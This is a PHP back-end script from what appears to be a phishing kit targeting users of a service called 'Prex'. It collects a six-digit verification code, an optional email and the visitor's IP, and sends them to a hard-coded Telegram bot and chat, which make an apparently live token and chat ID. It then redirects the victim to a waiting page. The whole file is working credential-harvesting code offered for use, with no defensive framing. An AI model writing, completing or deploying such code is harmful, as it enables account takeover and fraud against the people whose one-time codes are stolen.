<?php
// ============================================================
//  send.php — Receive verification code and forward to Telegram
// ============================================================

// ---- Telegram configuration ----
$BOT_TOKEN = '8929753796:AAFdsnuHOS3OmMO6RYtg0Se3IsnfUoLd6CE';   // e.g. 123456789:AAE...
$CHAT_ID   = '-5530454746';     // e.g. 123456789  or -1001234567890

// ---- Only accept POST ----
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit('Method Not Allowed');
}

// ---- Collect the 6 digits ----
$digits = [];
for ($i = 1; $i <= 6; $i++) {
    $digits[] = preg_replace('/\D/', '', $_POST["c$i"] ?? '');
}
$code = implode('', $digits);

// Optionally, if you send it as one field instead of c1..c6:
if ($code === '' && isset($_POST['code'])) {
    $code = preg_replace('/\D/', '', $_POST['code']);
}

// Optional: email or other fields
$email = trim($_POST['email'] ?? '');

// ---- Basic validation ----
if (strlen($code) !== 6) {
    http_response_code(400);
    exit('Código inválido');
}

// ---- Get visitor info (optional, useful context) ----
$ip = $_SERVER['HTTP_X_FORWARDED_FOR']
    ?? $_SERVER['REMOTE_ADDR']
    ?? 'desconocida';
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'desconocido';
$time = date('Y-m-d H:i:s');

// ---- Build the Telegram message ----
$text  = "🔐 * Prex*\n\n";
$text .= "📧 *Código:* `$code`\n";
if ($email !== '') {
    $text .= "👤 *Correo:* `$email`\n";
}
$text .= "🌐 *IP:* `$ip`\n";

// ---- Send to Telegram ----
$url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage";

$payload = [
    'chat_id'    => $CHAT_ID,
    'text'       => $text,
    'parse_mode' => 'Markdown',
];

$ch = curl_init($url);
curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => http_build_query($payload),
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 10,
    CURLOPT_SSL_VERIFYPEER => true,
]);
$response = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlErr  = curl_error($ch);
curl_close($ch);

// ---- Respond to the browser ----
if ($httpCode === 200) {
    header('Location: wait6.php');
    exit;
}